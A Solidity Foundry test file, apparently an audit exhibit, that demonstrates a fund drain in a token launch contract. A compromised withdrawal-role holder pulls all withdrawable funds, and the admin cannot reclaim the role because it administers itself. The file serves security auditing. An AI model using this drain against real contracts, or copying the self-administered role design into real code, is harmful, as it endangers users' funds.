// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_14_L03_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(testWithdrawalAddress);
        _protocol(address(launch));

        _setupCompletedGroup();

        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        assertGt(withdrawable, 0, "no withdrawable funds");

        // Compromised withdrawal role holder drains funds to itself
        vm.prank(testWithdrawalAddress);
        launch.withdraw(address(currency), withdrawable);

        // Admin (DEFAULT_ADMIN_ROLE) cannot recover the withdrawal role:
        // WITHDRAWAL_ROLE's role admin is WITHDRAWAL_ROLE itself.
        vm.prank(admin.addr);
        (bool ok,) = address(launch).call(
            abi.encodeWithSelector(bytes4(keccak256("grantRole(bytes32,address)")), keccak256("WITHDRAWAL_ROLE"), address(0xBEEF))
        );
        assertFalse(ok, "admin recovered withdrawal role");

        assertEq(currency.balanceOf(testWithdrawalAddress), withdrawable, "funds not drained");
    }

    function _setupCompletedGroup() private {
        _setupLaunchGroup();
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = testLaunchParticipationId;
        address[] memory users = new address[](1);
        users[0] = user1;
        _setupParticipations(ids, users);

        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, ids);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }
}
